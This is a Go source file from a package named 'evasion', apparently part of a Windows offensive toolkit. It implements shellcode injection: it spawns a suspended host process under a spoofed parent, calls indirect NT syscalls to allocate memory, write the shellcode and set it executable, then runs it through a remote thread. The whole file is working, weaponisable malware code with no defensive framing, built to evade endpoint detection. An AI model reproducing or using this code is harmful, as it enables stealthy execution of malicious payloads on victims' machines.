package evasion


import (
	"fmt"
	"unsafe"

	"log"

	"golang.org/x/sys/windows"
)

func InjectShellcode(shellcode []byte, hostProcess string, parentName string) error {
	if len(shellcode) == 0 {
		return fmt.Errorf("shellcode is empty")
	}

	log.Printf("[hollow] Injecting %d bytes into %s (parent: %s)", len(shellcode), hostProcess, parentName)

	pid, procHandle, threadHandle, err := spawnSuspended(hostProcess, parentName)
	if err != nil {
		return fmt.Errorf("failed to spawn suspended process: %w", err)
	}
	defer windows.CloseHandle(threadHandle)

	log.Printf("[hollow] Spawned suspended PID %d", pid)

	var baseAddr uintptr
	regionSize := uintptr(len(shellcode))

	err = IndirectNtAllocateVirtualMemory(
		procHandle,
		&baseAddr,
		0,
		&regionSize,
		windows.MEM_COMMIT|windows.MEM_RESERVE,
		windows.PAGE_READWRITE,
	)
	if err != nil {
		windows.TerminateProcess(procHandle, 1)
		return fmt.Errorf("NtAllocateVirtualMemory failed: %w", err)
	}

	log.Printf("[hollow] Allocated 0x%x bytes at 0x%x", regionSize, baseAddr)

	var bytesWritten uintptr
	err = IndirectNtWriteVirtualMemory(
		procHandle,
		baseAddr,
		unsafe.Pointer(&shellcode[0]),
		uintptr(len(shellcode)),
		&bytesWritten,
	)
	if err != nil {
		windows.TerminateProcess(procHandle, 1)
		return fmt.Errorf("NtWriteVirtualMemory failed: %w", err)
	}

	log.Printf("[hollow] Wrote %d bytes of shellcode", bytesWritten)

	var oldProtect uint32
	err = IndirectNtProtectVirtualMemory(
		procHandle,
		&baseAddr,
		&regionSize,
		windows.PAGE_EXECUTE_READ,
		&oldProtect,
	)
	if err != nil {
		windows.TerminateProcess(procHandle, 1)
		return fmt.Errorf("NtProtectVirtualMemory failed: %w", err)
	}

	log.Printf("[hollow] Memory protection changed to RX")

	var remoteThread windows.Handle
	err = IndirectNtCreateThreadEx(
		&remoteThread,
		windows.THREAD_ALL_ACCESS,
		procHandle,
		baseAddr,
		0,
	)
	if err != nil {
		windows.TerminateProcess(procHandle, 1)
		return fmt.Errorf("NtCreateThreadEx failed: %w", err)
	}
	defer windows.CloseHandle(remoteThread)

	log.Printf("[hollow] Remote thread created, shellcode executing in PID %d", pid)

	return nil
}

func spawnSuspended(targetExe string, parentName string) (uint32, windows.Handle, windows.Handle, error) {
	parentPID, err := findProcessPID(parentName)
	if err != nil {
		log.Printf("[hollow] Parent %s not found, spawning without spoofing", parentName)
		parentPID = 0
	}

	type STARTUPINFOEX struct {
		windows.StartupInfo
		AttributeList uintptr
	}

	si := STARTUPINFOEX{}
	si.Cb = uint32(unsafe.Sizeof(si))

	var attrList []byte
	creationFlags := uint32(windows.CREATE_SUSPENDED | windows.CREATE_NO_WINDOW)

	if parentPID != 0 {
		parentHandle, err := windows.OpenProcess(windows.PROCESS_CREATE_PROCESS, false, parentPID)
		if err == nil {
			defer windows.CloseHandle(parentHandle)

			var attrListSize uintptr
			procInitializeProcThreadAttr.Call(0, 1, 0, uintptr(unsafe.Pointer(&attrListSize)))
			attrList = make([]byte, attrListSize)

			ret, _, _ := procInitializeProcThreadAttr.Call(
				uintptr(unsafe.Pointer(&attrList[0])),
				1, 0,
				uintptr(unsafe.Pointer(&attrListSize)),
			)
			if ret != 0 {
				procUpdateProcThreadAttr.Call(
					uintptr(unsafe.Pointer(&attrList[0])),
					0,
					PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
					uintptr(unsafe.Pointer(&parentHandle)),
					unsafe.Sizeof(parentHandle),
					0, 0,
				)
				si.AttributeList = uintptr(unsafe.Pointer(&attrList[0]))
				creationFlags |= EXTENDED_STARTUPINFO_PRESENT
			}
		}
	}

	var pi windows.ProcessInformation
	targetPtr, err := windows.UTF16PtrFromString(targetExe)
	if err != nil {
		return 0, 0, 0, fmt.Errorf("UTF16PtrFromString: %w", err)
	}

	ret, _, callErr := procCreateProcessW.Call(
		uintptr(unsafe.Pointer(targetPtr)),
		0, 0, 0, 0,
		uintptr(creationFlags),
		0, 0,
		uintptr(unsafe.Pointer(&si)),
		uintptr(unsafe.Pointer(&pi)),
	)
	if ret == 0 {
		return 0, 0, 0, fmt.Errorf("CreateProcess failed: %w", callErr)
	}

	if attrList != nil {
		procDeleteProcThreadAttr.Call(uintptr(unsafe.Pointer(&attrList[0])))
	}

	return pi.ProcessId, pi.Process, pi.Thread, nil
}
